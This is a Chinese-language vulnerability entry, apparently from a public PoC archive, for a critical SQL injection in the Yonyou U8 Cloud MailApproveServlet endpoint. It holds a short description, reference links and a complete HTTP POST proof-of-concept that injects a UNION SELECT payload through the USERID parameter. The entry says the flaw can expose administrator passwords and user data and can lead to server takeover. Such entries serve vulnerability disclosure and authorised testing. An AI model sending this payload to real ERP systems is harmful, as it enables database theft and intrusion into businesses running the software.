---
title: 用友 U8 Cloud /service/~uap/nc.bs.pf.pub.MailApproveServlet SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友U8 Cloud
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/sfOohHlmpXYAm575w3gZcvmhejAv8Alpzm1NYr70w4y5NUjBwpd0V1y2BAY_al6qGaa8XIkfIAYOwN6_IoRju0KflI31gHadKW36WLfu0viGx7QQqTP0T1oPmj_DOodhd16vDFzN
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3approveservlet%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.scribd.com/document/870380103/2025-Attack-Defense-Vulnerability-List
- https://mrxn.net/jswz/yonyou-u8cloud-MARosterPhotoServlet-sqli.html
- https://github.com/eeeeeeeeee-code/POC
- https://www.ufida168.com/case_detail/2981.html
---

# 用友 U8 Cloud /service/~uap/nc.bs.pf.pub.MailApproveServlet SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sfOohHlmpXYAm575w3gZcvmhejAv8Alpzm1NYr70w4y5NUjBwpd0V1y2BAY_al6qGaa8XIkfIAYOwN6_IoRju0KflI31gHadKW36WLfu0viGx7QQqTP0T1oPmj_DOodhd16vDFzN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友U8 Cloud
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

用友U8 Cloud是用友网络科技股份有限公司面向中型企业推出的企业级云端ERP管理平台，是基于云计算、大数据、移动互联网等新技术构建的新一代企业管理软件。该产品涵盖财务管理、供应链管理、人力资源管理、客户关系管理、资产管理等核心业务模块，支持多组织、多账簿、多币种的复杂业务场景，广泛应用于制造、流通、服务、建筑等行业。用友U8 Cloud的nc.bs.pf.pub.MailApproveServlet 接口存在SQL注入漏洞，攻击者可利用该漏洞获取数据库中的敏感信息（如管理员密码、用户个人信息），甚至在高权限的情况下可以向服务器中写入木马，进一步获取服务器系统权限，造成严重的数据泄露和系统控制风险。

## PoC

```http
POST /service/~uap/nc.bs.pf.pub.MailApproveServlet HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 291
Content-Type: application/x-www-form-urlencoded

NEEDDISPATCH=&BILLID=1&BILLTYPE=BJ&USERID=admin'%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2Csys.fn_sqlvarbasetostr(HashBytes('MD5'%2C'arqppmjl'))%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL--%20dXRM&PASSWORD=admin&RESULT=APPROVED&DATASOURCE=U8cloud
```

独立文件：[`pocs/2026/2026_用友-u8-cloud-service-uap-nc-bs-pf-pub-mailapproveservlet-sql-注入漏洞.http`](../../pocs/2026/2026_用友-u8-cloud-service-uap-nc-bs-pf-pub-mailapproveservlet-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3approveservlet%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.scribd.com/document/870380103/2025-Attack-Defense-Vulnerability-List
- https://mrxn.net/jswz/yonyou-u8cloud-MARosterPhotoServlet-sqli.html
- https://github.com/eeeeeeeeee-code/POC
- https://www.ufida168.com/case_detail/2981.html
